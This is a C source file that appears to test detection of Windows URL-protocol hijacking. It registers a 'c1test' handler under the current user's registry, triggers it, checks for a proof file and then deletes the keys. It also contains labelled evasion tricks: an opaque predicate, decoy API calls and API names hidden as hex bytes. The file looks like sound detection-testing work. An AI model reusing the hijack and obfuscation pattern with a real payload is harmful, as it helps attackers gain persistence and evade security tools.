
#include "../shared/c1_proof.h"
#include <windows.h>
#include <shellapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define PROTOCOL_NAME "c1test"
#define PROTOCOL_KEY  "Software\\Classes\\" PROTOCOL_NAME
#define COMMAND_KEY   "Software\\Classes\\" PROTOCOL_NAME "\\shell\\open\\command"


static void cleanup_registry(void) {
    RegDeleteKeyA(HKEY_CURRENT_USER, COMMAND_KEY);
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\Classes\\" PROTOCOL_NAME "\\shell\\open");
    RegDeleteKeyA(HKEY_CURRENT_USER, "Software\\Classes\\" PROTOCOL_NAME "\\shell");
    RegDeleteKeyA(HKEY_CURRENT_USER, PROTOCOL_KEY);
}

typedef VOID (WINAPI *pfn_Sleep_t)(DWORD);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(int argc, char *argv[]) {
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_Sleep[] = {0x53, 0x6c, 0x65, 0x65, 0x70, 0x00};
    pfn_Sleep_t pfn_Sleep = (pfn_Sleep_t)GetProcAddress(h_k32, s_Sleep);
    if (!pfn_Sleep) return 1;

    
    if (argc >= 2 && strncmp(argv[1], PROTOCOL_NAME "://", strlen(PROTOCOL_NAME) + 3) == 0) {
        
        int rc = write_c1_proof("g2_17_url_protocol", "URLProtocolHijack");
        if (rc != 0) {
            fprintf(stderr, "[url_protocol:handler] write_c1_proof failed: %d\n", rc);
            return EXIT_FAILURE;
        }
        return EXIT_SUCCESS;
    }

    
    char selfPath[MAX_PATH];
    if (!GetModuleFileNameA(NULL, selfPath, MAX_PATH)) {
        fprintf(stderr, "[url_protocol:setup] GetModuleFileNameA failed: %lu\n",
                GetLastError());
        return EXIT_FAILURE;
    }

    
    CreateDirectoryA("C:\\C1_Sandbox", NULL);

    
    DeleteFileA(C1_PROOF_PATH);

    
    char cmd[MAX_PATH + 16];
    snprintf(cmd, sizeof(cmd), "\"%s\" \"%%1\"", selfPath);

    printf("[url_protocol:setup] Self path: %s\n", selfPath);
    printf("[url_protocol:setup] Registering HKCU protocol handler: %s\n", PROTOCOL_NAME);

    
    HKEY hProtoKey = NULL;
    LONG lRes = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        PROTOCOL_KEY,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_WRITE,
        NULL,
        &hProtoKey,
        NULL);
    if (lRes != ERROR_SUCCESS) {
        fprintf(stderr, "[url_protocol:setup] RegCreateKeyExA(%s) failed: %ld\n",
                PROTOCOL_KEY, lRes);
        return EXIT_FAILURE;
    }

    const char *desc = "URL:c1test Protocol";
    RegSetValueExA(hProtoKey, NULL, 0, REG_SZ, (const BYTE *)desc, (DWORD)(strlen(desc) + 1));
    
    RegSetValueExA(hProtoKey, "URL Protocol", 0, REG_SZ, (const BYTE *)"", 1);
    RegCloseKey(hProtoKey);

    
    HKEY hCmdKey = NULL;
    lRes = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        COMMAND_KEY,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_WRITE,
        NULL,
        &hCmdKey,
        NULL);
    if (lRes != ERROR_SUCCESS) {
        fprintf(stderr, "[url_protocol:setup] RegCreateKeyExA(%s) failed: %ld\n",
                COMMAND_KEY, lRes);
        cleanup_registry();
        return EXIT_FAILURE;
    }

    RegSetValueExA(hCmdKey, NULL, 0, REG_SZ, (const BYTE *)cmd, (DWORD)(strlen(cmd) + 1));
    RegCloseKey(hCmdKey);

    printf("[url_protocol:setup] Protocol handler registered to: %s\n", cmd);

    
    const char *testUrl = PROTOCOL_NAME "://g2_17_url_protocol/proof";
    printf("[url_protocol:setup] Triggering URL: %s\n", testUrl);

    HINSTANCE hInst = ShellExecuteA(NULL, "open", testUrl, NULL, NULL, SW_HIDE);
    if ((INT_PTR)hInst <= 32) {
        fprintf(stderr, "[url_protocol:setup] ShellExecuteA failed with code: %Id\n",
                (INT_PTR)hInst);
        cleanup_registry();
        return EXIT_FAILURE;
    }

    
    BOOL proofFound = FALSE;
    for (int i = 0; i < 20; i++) {
        pfn_Sleep(250);
        DWORD attr = GetFileAttributesA(C1_PROOF_PATH);
        if (attr != INVALID_FILE_ATTRIBUTES) {
            proofFound = TRUE;
            break;
        }
    }

    
    cleanup_registry();
    printf("[url_protocol:setup] Registry keys cleaned up.\n");

    if (!proofFound) {
        fprintf(stderr, "[url_protocol:setup] Proof file was not created by handler.\n");
        return EXIT_FAILURE;
    }

    printf("[url_protocol:setup] URL Protocol Hijacking verified — proof confirmed at %s\n",
           C1_PROOF_PATH);
    return EXIT_SUCCESS;
}
